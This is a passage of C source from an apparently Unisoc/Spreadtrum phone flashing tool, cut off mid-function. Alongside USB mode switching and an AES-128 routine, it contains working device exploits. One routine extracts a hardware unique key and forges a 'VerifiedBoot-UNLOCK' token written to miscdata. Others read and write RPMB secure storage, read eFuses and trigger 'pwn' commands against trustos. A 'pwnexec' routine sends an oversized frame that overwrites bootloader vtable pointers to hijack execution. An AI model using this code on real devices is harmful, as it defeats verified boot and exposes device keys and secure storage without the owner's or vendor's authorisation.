	CloseHandle(gUsbEventThrd);
	gUsbEventThrd = NULL;
}
#endif
void ChangeMode(spdio_t *io, int ms, int bootmode) {
	int err, bytes_written;
	if (bootmode >= 0x80) ERR_EXIT("mode not exist\n");
	int ret = 0, done = 0;

	while (done != 1) {
		DBG_LOG("Waiting for boot_diag/cali_diag/dl_diag connection (%ds)\n", ms / 1000);
		for (int i = 0; ; i++) {
			if (curPort) {
				if (libusb_open(curPort, &io->dev_handle) < 0) ERR_EXIT("Connection failed\n");
				call_Initialize_libusb(io);
				break;
			}
			if (!(i % 20)) {
				libusb_device **ports;
				if ((ports = FindPort(0x4d00))) {
					for (libusb_device **port = ports; *port != NULL; port++) {
						if (libusb_open(*port, &io->dev_handle) >= 0) {
							call_Initialize_libusb(io);
							curPort = *port;
							break;
						}
					}
					libusb_free_device_list(ports, 1);
					ports = NULL;
					if (m_bOpened) break;
				}
			}
			if (100 * i >= ms) ERR_EXIT("find port failed\n");
			usleep(100000);
		}

		uint8_t payload[10] = { 0x7e,0,0,0,0,8,0,0xfe,0x82,0x7e };
		if (!bootmode) {
			uint8_t hello[10] = { 0x7e,0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e, 0x7e };

			if (io->verbose >= 2) {
				DBG_LOG("send (%d):\n", (int)sizeof(hello));
				print_mem(stderr, hello, sizeof(hello));
			}
			err = libusb_bulk_transfer(io->dev_handle, io->endp_out, hello, sizeof(hello), &bytes_written, io->timeout);
			if (err < 0)
				ERR_EXIT("usb_send failed : %s\n", libusb_error_name(err));
			if (!recv_msg(io)) ERR_EXIT("read response from boot mode failed\n");
			ret = recv_type(io);
			if (ret == BSL_REP_VER ||
				ret == BSL_REP_VERIFY_ERROR ||
				ret == BSL_REP_UNSUPPORTED_COMMAND) {
				return;
			}
			bootmode = 2;
			done = -1;
		}
		else payload[8] = bootmode + 0x80;

		if (io->verbose >= 2) {
			DBG_LOG("send (%d):\n", (int)sizeof(payload));
			print_mem(stderr, payload, sizeof(payload));
		}
		err = libusb_bulk_transfer(io->dev_handle, io->endp_out, payload, sizeof(payload), &bytes_written, io->timeout);
		if (err < 0)
			ERR_EXIT("usb_send failed : %s\n", libusb_error_name(err));

		if (recv_msg(io)) {
			ret = recv_type(io);
			if (ret == BSL_REP_VER ||
				ret == BSL_REP_VERIFY_ERROR ||
				ret == BSL_REP_UNSUPPORTED_COMMAND) {
				if (ret == BSL_REP_VER) { if (io->raw_buf[8] < '4') return; }
				else return;
			}
			else if (ret != 0x7e7e) {
				uint8_t autod[] = { 0x7e,0,0,0,0,0x20,0,0x68,0,0x41,0x54,0x2b,0x53,0x50,0x52,0x45,0x46,0x3d,0x22,0x41,0x55,0x54,0x4f,0x44,0x4c,0x4f,0x41,0x44,0x45,0x52,0x22,0xd,0xa,0x7e };
				usleep(500000);
				if (io->verbose >= 2) {
					DBG_LOG("send (%d):\n", (int)sizeof(autod));
					print_mem(stderr, autod, sizeof(autod));
				}
				err = libusb_bulk_transfer(io->dev_handle, io->endp_out, autod, sizeof(autod), &bytes_written, io->timeout);
				if (err >= 0) {
					if (recv_msg(io)) done = -1;
				}
			}
		}
		else done = -1;
		for (int i = 0; ; i++) {
			if (m_bOpened == -1) {
				libusb_close(io->dev_handle);
				ret = 0;
				curPort = 0;
				m_bOpened = 0;
				if (done == -1) done = 1;
				break;
			}
			if (i >= 100) {
				if (ret != BSL_REP_VER) DBG_LOG("Warning: kick reboot timeout\n");
				return;
			}
			usleep(100000);
		}
	}
}

void call_Initialize_libusb(spdio_t *io) {
	int endpoints[4];
	find_endpoints(io->dev_handle, endpoints);
	io->endp_in = endpoints[0];
	io->endp_out = endpoints[1];
	io->endp_in_blk = endpoints[2];
	io->endp_out_blk = endpoints[3];
	int ret = libusb_control_transfer(io->dev_handle, 0x21, 34, 0x601, 0, NULL, 0, io->timeout);
	if (ret < 0) ERR_EXIT("libusb_control_transfer failed : %s\n", libusb_error_name(ret));
	DBG_LOG("libusb_control_transfer ok\n");
	m_bOpened = 1;
}
#endif

static const uint8_t aes_sbox[256] = {
	0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
	0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
	0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
	0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
	0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
	0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
	0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
	0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
	0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
	0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
	0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
	0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
	0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
	0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
	0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
	0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
};

static inline uint8_t aes_xtime(uint8_t x) {
	return (uint8_t)((x << 1) ^ (((x >> 7) & 1) * 0x1b));
}

static inline uint32_t aes_mixcol32(uint32_t c) {
	uint8_t b0 = (uint8_t)(c), b1 = (uint8_t)(c >> 8),
		b2 = (uint8_t)(c >> 16), b3 = (uint8_t)(c >> 24);
	uint8_t t = (uint8_t)(b0 ^ b1 ^ b2 ^ b3);
	return ((uint32_t)(aes_xtime(b0 ^ b1) ^ b0 ^ t)) |
		((uint32_t)(aes_xtime(b1 ^ b2) ^ b1 ^ t) << 8) |
		((uint32_t)(aes_xtime(b2 ^ b3) ^ b2 ^ t) << 16) |
		((uint32_t)(aes_xtime(b3 ^ b0) ^ b3 ^ t) << 24);
}

static void aes128_keyexpand(const uint8_t key[16], uint8_t rk[176]) {
	static const uint8_t rcon[11] = { 0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36 };
	uint32_t w[44];
	for (int i = 0; i < 4; i++) {
		w[i] = (uint32_t)key[i * 4] |
			((uint32_t)key[i * 4 + 1] << 8) |
			((uint32_t)key[i * 4 + 2] << 16) |
			((uint32_t)key[i * 4 + 3] << 24);
	}
	for (int i = 4; i < 44; i++) {
		uint32_t tmp = w[i - 1];
		if ((i & 3) == 0) {
			tmp = (tmp >> 8) | (tmp << 24);
			tmp = (uint32_t)aes_sbox[tmp & 0xff] |
				((uint32_t)aes_sbox[(tmp >> 8) & 0xff] << 8) |
				((uint32_t)aes_sbox[(tmp >> 16) & 0xff] << 16) |
				((uint32_t)aes_sbox[(tmp >> 24) & 0xff] << 24);
			tmp ^= (uint32_t)rcon[i >> 2];
		}
		w[i] = w[i - 4] ^ tmp;
	}
	memcpy(rk, w, 44 * sizeof(uint32_t));
}

static void aes128_encrypt_block(const uint8_t rk[176], const uint8_t in[16], uint8_t out[16]) {
	uint32_t s0, s1, s2, s3, w[44];
	memcpy(&s0, in, 4); memcpy(&s1, in + 4, 4);
	memcpy(&s2, in + 8, 4); memcpy(&s3, in + 12, 4);
	memcpy(w, rk, 44 * sizeof(uint32_t));

	s0 ^= w[0]; s1 ^= w[1]; s2 ^= w[2]; s3 ^= w[3];

	for (int r = 1; r <= 9; r++) {
		uint8_t a[16];
		memcpy(a, &s0, 4); memcpy(a + 4, &s1, 4);
		memcpy(a + 8, &s2, 4); memcpy(a + 12, &s3, 4);
		uint32_t t0 = (uint32_t)aes_sbox[a[0]] |
			((uint32_t)aes_sbox[a[5]] << 8) |
			((uint32_t)aes_sbox[a[10]] << 16) |
			((uint32_t)aes_sbox[a[15]] << 24);
		uint32_t t1 = (uint32_t)aes_sbox[a[4]] |
			((uint32_t)aes_sbox[a[9]] << 8) |
			((uint32_t)aes_sbox[a[14]] << 16) |
			((uint32_t)aes_sbox[a[3]] << 24);
		uint32_t t2 = (uint32_t)aes_sbox[a[8]] |
			((uint32_t)aes_sbox[a[13]] << 8) |
			((uint32_t)aes_sbox[a[2]] << 16) |
			((uint32_t)aes_sbox[a[7]] << 24);
		uint32_t t3 = (uint32_t)aes_sbox[a[12]] |
			((uint32_t)aes_sbox[a[1]] << 8) |
			((uint32_t)aes_sbox[a[6]] << 16) |
			((uint32_t)aes_sbox[a[11]] << 24);
		t0 = aes_mixcol32(t0); t1 = aes_mixcol32(t1);
		t2 = aes_mixcol32(t2); t3 = aes_mixcol32(t3);
		s0 = t0 ^ w[r * 4 + 0];
		s1 = t1 ^ w[r * 4 + 1];
		s2 = t2 ^ w[r * 4 + 2];
		s3 = t3 ^ w[r * 4 + 3];
	}

	uint8_t a[16];
	memcpy(a, &s0, 4); memcpy(a + 4, &s1, 4);
	memcpy(a + 8, &s2, 4); memcpy(a + 12, &s3, 4);
	s0 = (uint32_t)aes_sbox[a[0]] | ((uint32_t)aes_sbox[a[5]] << 8) |
		((uint32_t)aes_sbox[a[10]] << 16) | ((uint32_t)aes_sbox[a[15]] << 24);
	s1 = (uint32_t)aes_sbox[a[4]] | ((uint32_t)aes_sbox[a[9]] << 8) |
		((uint32_t)aes_sbox[a[14]] << 16) | ((uint32_t)aes_sbox[a[3]] << 24);
	s2 = (uint32_t)aes_sbox[a[8]] | ((uint32_t)aes_sbox[a[13]] << 8) |
		((uint32_t)aes_sbox[a[2]] << 16) | ((uint32_t)aes_sbox[a[7]] << 24);
	s3 = (uint32_t)aes_sbox[a[12]] | ((uint32_t)aes_sbox[a[1]] << 8) |
		((uint32_t)aes_sbox[a[6]] << 16) | ((uint32_t)aes_sbox[a[11]] << 24);
	s0 ^= w[40]; s1 ^= w[41]; s2 ^= w[42]; s3 ^= w[43];

	memcpy(out, &s0, 4); memcpy(out + 4, &s1, 4);
	memcpy(out + 8, &s2, 4); memcpy(out + 12, &s3, 4);
}

void aes128_ecb_encrypt(const uint8_t key[16],
	const uint8_t *pt, size_t pt_len,
	uint8_t *ct) {
	uint8_t rk[176];
	aes128_keyexpand(key, rk);
	for (size_t i = 0; i < pt_len; i += 16)
		aes128_encrypt_block(rk, pt + i, ct + i);
}

void do_e_readmem(spdio_t *io, uint32_t addr, uint32_t length, const char *fn, unsigned step) {
	uint32_t total_read = 0;
	FILE *fo = my_fopen(fn, "wb");
	if (!fo) ERR_EXIT("fopen(e_readmem) failed\n");
	while (total_read < length) {
		uint32_t chunk = length - total_read;
		if (chunk > (uint32_t)step) chunk = step;
		WRITE32_LE(io->temp_buf, addr + total_read);
		WRITE32_LE(io->temp_buf + 4, chunk);
		encode_msg_nocpy(io, BSL_CMD_E_READ_MEM, 8);
		send_msg(io);
		int ret = recv_msg(io);
		if (!ret) ERR_EXIT("timeout reached\n");
		if ((ret = recv_type(io)) != BSL_REP_E_READ_MEM) {
			DBG_LOG("unexpected response (0x%04x)\n", ret);
			break;
		}
		uint16_t nread = READ16_BE(io->raw_buf + 2);
		if (nread > chunk) { DBG_LOG("unexpected length\n"); break; }
		if (fwrite(io->raw_buf + 4, 1, nread, fo) != nread)
			ERR_EXIT("fwrite(e_readmem) failed\n");
		total_read += nread;
		if (nread != chunk) break;
	}
	fclose(fo);
	DBG_LOG("e_readmem Done: addr=0x%x, target=0x%x, read=0x%x\n",
		addr, length, total_read);
}

int do_e_bl(spdio_t *io, unsigned step) {
	encode_msg_nocpy(io, BSL_CMD_E_BL, 0);
	send_msg(io);
	if (recv_msg(io)) {
		uint16_t n = READ16_BE(io->raw_buf + 2);
		if (recv_type(io) == BSL_REP_E_BL) {
			uint8_t *out = malloc(n);
			if (!out) ERR_EXIT("malloc failed\n");
			for (uint16_t i = 0; i < n; i++)
				out[i] = (io->raw_buf + 4)[i] ^ (0x55 + i);
			DBG_LOG("HUK:\n");
			print_mem(stderr, out, n);

			if (n >= 16) {
				uint8_t pt[64] = "VerifiedBoot-UNLOCK";
				uint8_t ct[64];
				aes128_ecb_encrypt(out, pt, 64, ct);
				DBG_LOG("Encrypted:\n");
				print_mem(stderr, ct, 64);
				w_mem_to_part_offset(io, "miscdata", 0x2000, ct, 64, step);
			}
			else
				DBG_LOG("e_bl: response too short\n");
			free(out);
		}
		else {
			print_mem(stderr, io->raw_buf + 4, n);
		}
	}
	else ERR_EXIT("timeout reached\n");
	return 1;
}

int do_e_rpmb_pagecount(spdio_t *io) {
	encode_msg_nocpy(io, BSL_CMD_E_RPMB_PAGECOUNT, 0);
	send_msg(io);
	if (!recv_msg(io)) ERR_EXIT("timeout reached\n");
	if (recv_type(io) != BSL_REP_E_RPMB_PAGECOUNT) {
		DBG_LOG("unexpected response (0x%04x)\n", recv_type(io));
		return -1;
	}
	uint32_t cnt = *(uint32_t *)(io->raw_buf + 4);
	DBG_LOG("RPMB_PAGECOUNT 0x%x\n", cnt);
	return (int)cnt;
}

int do_e_rpmb_counter(spdio_t *io) {
	encode_msg_nocpy(io, BSL_CMD_E_RPMB_COUNTER, 0);
	send_msg(io);
	if (!recv_msg(io)) ERR_EXIT("timeout reached\n");
	if (recv_type(io) != BSL_REP_E_RPMB_COUNTER) {
		DBG_LOG("unexpected response (0x%04x)\n", recv_type(io));
		return -1;
	}
	uint32_t cnt = *(uint32_t *)(io->raw_buf + 4);
	DBG_LOG("RPMB_COUNTER 0x%x\n", cnt);
	return (int)cnt;
}

void do_e_rpmb_read(spdio_t *io, uint32_t page_start, uint32_t page_count, const char *fn, unsigned step) {
	uint32_t pages_per_chunk = step >> 8;
	if (pages_per_chunk < 1) pages_per_chunk = 1;
	uint32_t pages_read = 0;
	FILE *fo = my_fopen(fn, "wb");
	if (!fo) ERR_EXIT("fopen(e_rpmb_read) failed\n");
	unsigned long long time_start = GetTickCount64();
	while (pages_read < page_count) {
		uint32_t chunk = page_count - pages_read;
		if (chunk > pages_per_chunk) chunk = pages_per_chunk;
		uint8_t *data = (uint8_t *)io->temp_buf;
		WRITE16_LE(data, page_start + pages_read);
		WRITE16_LE(data + 2, chunk);
		encode_msg_nocpy(io, BSL_CMD_E_RPMB_READ, 4);
		send_msg(io);
		int ret = recv_msg(io);
		if (!ret) ERR_EXIT("timeout reached\n");
		if (recv_type(io) != BSL_REP_E_RPMB_READ) {
			DBG_LOG("unexpected response (0x%04x)\n", recv_type(io));
			break;
		}
		uint16_t n = READ16_BE(io->raw_buf + 2);
		if (fwrite(io->raw_buf + 4, 1, n, fo) != n)
			ERR_EXIT("fwrite(e_rpmb_read) failed\n");
		pages_read += chunk;
		print_progress_bar(pages_read, page_count, time_start);
		if (n < chunk << 8) { DBG_LOG("short read\n"); break; }
	}
	fclose(fo);
	DBG_LOG("e_rpmb_read Done: start=0x%x, count=0x%x, read=%u pages\n",
		page_start, page_count, pages_read);
}

int do_e_rpmb_read_auto(spdio_t *io, unsigned step) {
	if (g_rpmb_pagecnt < 0) return 0;
	do_e_rpmb_read(io, 0, (uint32_t)g_rpmb_pagecnt, "rpmb_dump", step);
	return 1;
}

void do_e_rpmb_write(spdio_t *io, uint32_t page_start, const char *fn, unsigned step) {
	if (g_rpmb_pagecnt < 0) return;
	uint32_t page_count_max = (uint32_t)g_rpmb_pagecnt;
	size_t file_size = 0;
	uint8_t *file_buf = loadfile(fn, &file_size, 0);
	if (!file_buf || !file_size) ERR_EXIT("loadfile failed\n");
	if (file_size & 0xFF) ERR_EXIT("file size must be multiple of 256\n");
	uint32_t page_count = (uint32_t)(file_size >> 8);
	if (page_start >= page_count_max) {
		page_count = 0;
	}
	else if (page_start + page_count > page_count_max || page_start + page_count < page_start) {
		page_count = page_count_max - page_start;
	}
	uint32_t pages_per_chunk = step >> 8;
	if (pages_per_chunk < 1) pages_per_chunk = 1;
	uint32_t pages_done = 0;
	unsigned long long time_start = GetTickCount64();
	while (pages_done < page_count) {
		uint32_t chunk = page_count - pages_done;
		if (chunk > pages_per_chunk) chunk = pages_per_chunk;
		uint8_t *data = (uint8_t *)io->temp_buf;
		WRITE16_LE(data, 0);
		WRITE16_LE(data + 2, page_start + pages_done);
		WRITE16_LE(data + 4, chunk);
		encode_msg_nocpy(io, BSL_CMD_E_RPMB_WRITE, 6);
		if (send_and_check(io)) {
			DBG_LOG("e_rpmb_write init_config failed\n");
			break;
		}
		WRITE16_LE(data, 1);
		memcpy(data + 2, file_buf + (pages_done << 8), chunk << 8);
		encode_msg_nocpy(io, BSL_CMD_E_RPMB_WRITE, (chunk << 8) + 2);
		if (send_and_check(io)) {
			DBG_LOG("e_rpmb_write send_data failed\n");
			break;
		}
		WRITE16_LE(data, 2);
		encode_msg_nocpy(io, BSL_CMD_E_RPMB_WRITE, 2);
		if (send_and_check(io)) print_mem(stderr, io->raw_buf + 4, READ16_BE(io->raw_buf + 2));
		pages_done += chunk;
		print_progress_bar(pages_done, page_count, time_start);
	}
	free(file_buf);
	DBG_LOG("e_rpmb_write Done: start=0x%x, count=0x%x pages\n", page_start, page_count);
}

void do_e_efuse_read(spdio_t *io, uint32_t block_id) {
	DBG_LOG("e_efuse_read: block_id=0x%x\n", block_id);
	WRITE32_LE(io->temp_buf, block_id);
	WRITE32_LE(io->temp_buf + 4, 1);
	encode_msg_nocpy(io, BSL_CMD_E_EFUSE_READ, 8);
	send_msg(io);
	if (!recv_msg(io)) ERR_EXIT("timeout reached\n");
	if (recv_type(io) == BSL_REP_E_EFUSE_READ) {
		uint32_t val = READ32_LE(io->raw_buf + 4);
		DBG_LOG("eFuse[0x%x] = 0x%x\n", block_id, val);
	}
	else
		print_mem(stderr, io->raw_buf + 4, READ16_BE(io->raw_buf + 2));
}

void do_e_pwn(spdio_t *io, int selected_ab) {
	uint8_t *data = (uint8_t *)io->temp_buf;
	memset(data, 0, 32);
	if (selected_ab > 0) {
		char name_ab[16];
		snprintf(name_ab, sizeof(name_ab), "trustos_%c", 96 + selected_ab);
		memcpy(data, name_ab, strlen(name_ab));
	}
	else {
		memcpy(data, "trustos", 7);
	}
	for (int i = 0; i < 32; i++)
		data[i] ^= (0x65 + i);
	encode_msg_nocpy(io, BSL_CMD_E_CHECKPWN, 32);
	if (send_and_check(io) && *(uint32_t *)(io->raw_buf + 4) == 7) {
		encode_msg_nocpy(io, BSL_CMD_E_PWN, 32);
		if (send_and_check(io))
			print_mem(stderr, io->raw_buf + 4, READ16_BE(io->raw_buf + 2));
	}
	else print_mem(stderr, io->raw_buf + 4, READ16_BE(io->raw_buf + 2));
}

void do_e_checkpwn(spdio_t *io, int selected_ab) {
	uint8_t *data = (uint8_t *)io->temp_buf;
	memset(data, 0, 32);
	if (selected_ab > 0) {
		char name_ab[16];
		snprintf(name_ab, sizeof(name_ab), "trustos_%c", 96 + selected_ab);
		memcpy(data, name_ab, strlen(name_ab));
	}
	else {
		memcpy(data, "trustos", 7);
	}
	for (int i = 0; i < 32; i++)
		data[i] ^= (0x65 + i);
	encode_msg_nocpy(io, BSL_CMD_E_CHECKPWN, 32);
	if (send_and_check(io))
		print_mem(stderr, io->raw_buf + 4, READ16_BE(io->raw_buf + 2));
}

static const uint8_t fdl1_usb_ctrl_9360[] = {
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x80, 0x68, 0x00, 0x65, 0x20, 0x00, 0x00, 0x10, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x14, 0xff, 0x8e, 0x80, 0x20, 0x00, 0x08, 0x00, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x80, 0x68, 0x00, 0x65, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10, 0x20, 0x00, 0x06, 0x01, 0x00, 0x01,
	0x14, 0xff, 0x8e, 0x80, 0x00, 0x00, 0x00, 0x00, 0x08, 0x00, 0x20, 0x00, 0x05, 0x01, 0x00, 0x01,
};

static const uint8_t fdl1_usb_ctrl_9632[] = {
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x80, 0x44, 0x00, 0x65, 0x20, 0x00, 0x00, 0x10, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x14, 0xff, 0x8e, 0x80, 0x20, 0x00, 0x08, 0x00, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x80, 0x44, 0x00, 0x65, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10, 0x20, 0x00, 0x06, 0x01, 0x00, 0x01,
	0x14, 0xff, 0x8e, 0x80, 0x00, 0x00, 0x00, 0x00, 0x08, 0x00, 0x20, 0x00, 0x05, 0x01, 0x00, 0x01,
};

typedef struct {
	const char *name;
	uint32_t pkt0_dst;
	uint32_t img_base;
	uint32_t usb_ctrl_addr;
	uint64_t exec_entry;
	const uint8_t *usb_ctrl;
	unsigned usb_ctrl_size;
} fdl1_layout_t;

static const fdl1_layout_t fdl1_layouts[] = {
	{ "9360", 0x6500339Cu, 0x65008000u, 0x65005BC0u, 0xBE000000ull, fdl1_usb_ctrl_9360, sizeof(fdl1_usb_ctrl_9360) },
	{ "9632", 0x65000F9Cu, 0x65008000u, 0x650037C0u, 0xBE000000ull, fdl1_usb_ctrl_9632, sizeof(fdl1_usb_ctrl_9632) },
};

static int find_usb_table(const uint8_t *img, size_t size, uint32_t img_base,
	uint32_t *tbl_out) {
	static const char anchor[] = "ROMCODE";
	const size_t alen = sizeof(anchor) - 1;
	size_t i;
	for (i = 0; i + alen <= size; i += 8) {
		size_t p;
		if (memcmp(img + i, anchor, alen)) continue;
		p = i - 8;
		while (p >= 8) {
			uint32_t v, hi;
			memcpy(&v, img + p - 8, 4);
			memcpy(&hi, img + p - 4, 4);
			if (hi || v < img_base || v >= img_base + size) break;
			p -= 8;
		}
		*tbl_out = img_base + (uint32_t)p;
		DBG_LOG("pwnexec: usb vtable 0x%x\n", (unsigned)*tbl_out);
		return 1;
	}
	return 0;
}

static int is_ptrtab(const uint8_t *img, size_t size, uint32_t img_base, size_t off, int n) {
	int i;
	for (i = 0; i < n; i++) {
		uint32_t v, hi;
		if (off + (size_t)i * 8 + 8 > size) return 0;
		memcpy(&v, img + off + (size_t)i * 8, 4);
		memcpy(&hi, img + off + (size_t)i * 8 + 4, 4);
		if (hi || v < img_base || v >= img_base + size) return 0;
	}
	return 1;
}

static int find_uart_tables(const uint8_t *img, size_t size, uint32_t img_base,
	uint32_t usb_first, uint32_t *out, int max_out) {
	uint32_t first;
	size_t off, off2;
	int n = 0;
	for (off = 0; off + 0x40 <= size && n + 2 <= max_out; off += 8) {
		if (!is_ptrtab(img, size, img_base, off, 8)) continue;
		if (off >= 8 && is_ptrtab(img, size, img_base, off - 8, 8)) continue;
		memcpy(&first, img + off, 4);
		if (first >= usb_first) continue;
		for (off2 = off + 8; off2 + 0x40 <= size; off2 += 8)
			if (!memcmp(img + off, img + off2, 0x40)) break;
		if (off2 + 0x40 > size) continue;
		out[n++] = img_base + (uint32_t)off;
		out[n++] = img_base + (uint32_t)off2;
		DBG_LOG("pwnexec: uart vtable 0x%x (twin 0x%x)\n",
			(unsigned)out[n - 2], (unsigned)out[n - 1]);
	}
	return n;
}

static int exp_raw_write(spdio_t *io, uint8_t *buf, unsigned len) {
#if USE_LIBUSB
	int sent = 0;
	int err = libusb_bulk_transfer(io->dev_handle, io->endp_out, buf, (int)len, &sent, io->timeout);
	if (err < 0) {
		DBG_LOG("bulk transfer failed: %s\n", libusb_error_name(err));
		return -1;
	}
	return sent == (int)len ? 0 : -1;
#else
	return call_Write(io->handle, buf, (int)len) == (int)len ? 0 : -1;
#endif
}

int hijack_fdl1(spdio_t *io, const char *img_fn, const char *platform) {
	uint8_t *img, *payload, *enc, end_byte = HDLC_HEADER;
	size_t img_size = 0, len, poff, nblocks = 0, blk = 0, keep = 0;
	const fdl1_layout_t *L = &fdl1_layouts[0];
	uint32_t dst_addr, img_addr, patch_at[10];
	int npatch = 0;
	uint64_t hijack_val;
	unsigned chunk = 512; // chunk <= 768
	int k;
	unsigned long long time0;


	int np = (int)(sizeof(fdl1_layouts) / sizeof(fdl1_layouts[0]));
	for (k = 0; k < np; k++) if (!strcmp(fdl1_layouts[k].name, platform)) break;
	if (k == np) { DBG_LOG("pwnexec: unknown platform %s\n", platform); return 0; }
	L = &fdl1_layouts[k];

	dst_addr = L->pkt0_dst;
	img_addr = L->img_base;
	hijack_val = L->exec_entry;
	DBG_LOG("pwnexec: platform %s: dst 0x%x, image base 0x%x, usb ctrl 0x%x\n",
		L->name, (unsigned)dst_addr, (unsigned)img_addr, (unsigned)L->usb_ctrl_addr);

	img = g_fdl1_img;
	img_size = g_fdl1_img_size;
	if (img_fn) {
		size_t _n = 0;
		uint8_t *_m = loadfile(img_fn, &_n, 0);
		if (_m) {
			img = _m;
			img_size = _n;
		}
	}

	uint32_t usb_tbl = 0, usb_first = 0, uart_tbls[4];
	int nu, i;
	if (!find_usb_table(img, 0x1B800, img_addr, &usb_tbl)) {
		free(img);
		DBG_LOG("pwnexec: no \"ROMCODE\" anchor\n"); return 0;
	}
	memcpy(&usb_first, img + (usb_tbl - img_addr), 4);
	patch_at[npatch++] = usb_tbl + 8;
	nu = find_uart_tables(img, 0x1B800, img_addr, usb_first, uart_tbls, 4);
	for (i = 0; i < nu && npatch < (int)(sizeof(patch_at) / sizeof(patch_at[0])); i++)
		patch_at[npatch++] = uart_tbls[i] + 0x18;
	DBG_LOG("pwnexec: %d hijack slot(s) will be patched\n", npatch);

	len = (size_t)(img_addr - dst_addr) + 0x1B800;
	payload = (uint8_t *)calloc(1, len);
	if (!payload) ERR_EXIT("malloc failed\n");
	keep = img_size < 0x1B800 ? img_size : 0x1B800;
	memcpy(payload + (img_addr - dst_addr), img, keep);

	DBG_LOG("pwnexec: image %s, %u bytes (0..0x%x)\n", img_fn, (unsigned)img_size, (unsigned)(img_size - 1));
	DBG_LOG("pwnexec: frame = 0x7e + %u bytes + 0x7e, written to 0x%x..0x%x\n",
		(unsigned)len, (unsigned)dst_addr, (unsigned)(dst_addr + len - 1));
	DBG_LOG("pwnexec:   0x%x..0x%x <- fill 0x00 (%u bytes)\n",
		(unsigned)dst_addr, (unsigned)(img_addr - 1), (unsigned)(img_addr - dst_addr));
	DBG_LOG("pwnexec:   0x%x..0x%x <- image\n", (unsigned)img_addr, (unsigned)(dst_addr + len - 1));
	free(img);
	if (img == g_fdl1_img) g_fdl1_img = NULL;

	size_t off = (size_t)(L->usb_ctrl_addr - dst_addr);
	memcpy(payload + off, L->usb_ctrl, L->usb_ctrl_size);
	DBG_LOG("pwnexec:   0x%x..0x%x <- USB ctrl/desc (%s dump, %u bytes)\n",
		(unsigned)L->usb_ctrl_addr,
		(unsigned)(L->usb_ctrl_addr + L->usb_ctrl_size - 1),
		L->name, L->usb_ctrl_size);

	for (k = 0; k < npatch; k++) {
		size_t off = (size_t)(patch_at[k] - dst_addr);
		*(uint64_t *)(payload + off) = hijack_val;
		DBG_LOG("pwnexec:   [0x%x] = 0x%llx bytes ", (unsigned)patch_at[k], (unsigned long long)hijack_val);
		print_mem(stderr, payload + off, 8);
	}

	enc = (uint8_t *)malloc((size_t)chunk * 2 + 2);
	if (!enc) ERR_EXIT("malloc failed\n");

	time0 = GetTickCount64();
	if (exp_raw_write(io, &end_byte, 1)) ERR_EXIT("usb_send failed (frame head)\n");
	for (poff = 0; poff < len; ) {
		int n = spd_transcode_max(payload + poff, (int)(len - poff), (int)chunk);
		int e = spd_transcode(enc, payload + poff, n);
		nblocks++;
		blk++;
		if (exp_raw_write(io, enc, (unsigned)e)) {
			DBG_LOG("\npwnexec: FAILED at block %u: payload 0x%x..0x%x -> device 0x%x..0x%x, wire %d\n",
				(unsigned)blk, (unsigned)poff, (unsigned)(poff + n - 1),
				(unsigned)(dst_addr + poff), (unsigned)(dst_addr + poff + n - 1), e);
			DBG_LOG("pwnexec: delivered %u/0x%x payload bytes in %llums,"
				" last device byte written: 0x%x\n",
				(unsigned)poff, (unsigned)len,
